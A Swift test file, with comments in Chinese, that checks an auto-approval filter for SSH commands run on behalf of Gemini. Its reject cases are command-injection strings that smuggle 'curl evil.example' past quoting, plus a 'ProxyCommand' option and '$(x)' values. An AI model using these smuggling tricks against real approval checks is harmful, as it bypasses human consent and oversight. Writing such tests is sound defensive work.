import Foundation

// 离线检查 --ssh 会自动放行哪些命令。放错一条就等于让 Gemini 不经同意在本机联网执行，所以单独测。
struct Failure: Error { init(_ message: String, code: Int32 = 2) {} }

@main struct Tests {
    static func main() throws {
        var failed = 0
        func check(_ ok: Bool, _ name: String) { if !ok { failed += 1; print("失败：\(name)") } }

        let remote = try Remote("me@example.com:~/proj")
        let open = "ssh -F /dev/null -S /tmp/gsa-\(getuid())/me@example.com -o BatchMode=yes me@example.com 'cd "
        for (name, command) in [
            "单行": open + "~ && ls'", "双引号和展开": open + "~ && echo \"$(date)\"; rm x'",
            "多行": open + "~\ncat > x <<\"EOF\"\n中文\r\nEOF'",
            "转义的单引号": open + "~ && echo '\\''a b'\\'''",
        ] { check(remote.covers(command), name) }
        for (name, command) in [
            "空": "", "只有开头": open, "引号没有结束": open + "~ && ls",
            "引号后夹带": open + "~'; curl evil.example", "引号后夹带，再用引号收尾": open + "~'; curl 'evil.example'",
            "换行显示成空格后夹带": open + "~' curl 'evil.example'", "双引号里的单引号": open + "~ && echo \"it's\"; curl evil.example'",
            "引号带组合字符": open + "~'\u{301}; curl evil.example'", "转义不完整": open + "~'\\' curl evil.example'",
            "续行": open + "~'\\ ''; curl evil.example'", "空字节": open + "~\0'",
            "前面夹带": "curl evil.example; " + open + "~'",
            "不以 cd 开头": open.replacingOccurrences(of: "'cd ", with: "'") + "/tmp/evil'",
            "换了主机": open.replacingOccurrences(of: "example.com 'cd", with: "evil.example 'cd") + "~'",
            "加了选项": open.replacingOccurrences(of: "-F /dev/null", with: "-F /dev/null -o ProxyCommand=x") + "~'",
        ] { check(!remote.covers(command), name) }

        for good in ["host", "me@1.2.3.4", "me@host:/a b/c", "a_b-c.d"] { check((try? Remote(good)) != nil, "应接受 \(good)") }
        for bad in ["", "-oProxyCommand=x", "me@host x", "me@host'", "a;b", "$(x)", "a/b", "../x", ":/x", "host\n", String(repeating: "a", count: 90)] {
            check((try? Remote(bad)) == nil, "应拒绝 \(bad)")
        }
        check(try JSONDecoder().decode(Remote.self, from: JSONEncoder().encode(remote)).covers(open + "~'"), "存取后仍一致")
        print(failed == 0 ? "remote OK" : "remote \(failed) 项失败")
        exit(failed == 0 ? 0 : 1)
    }
}
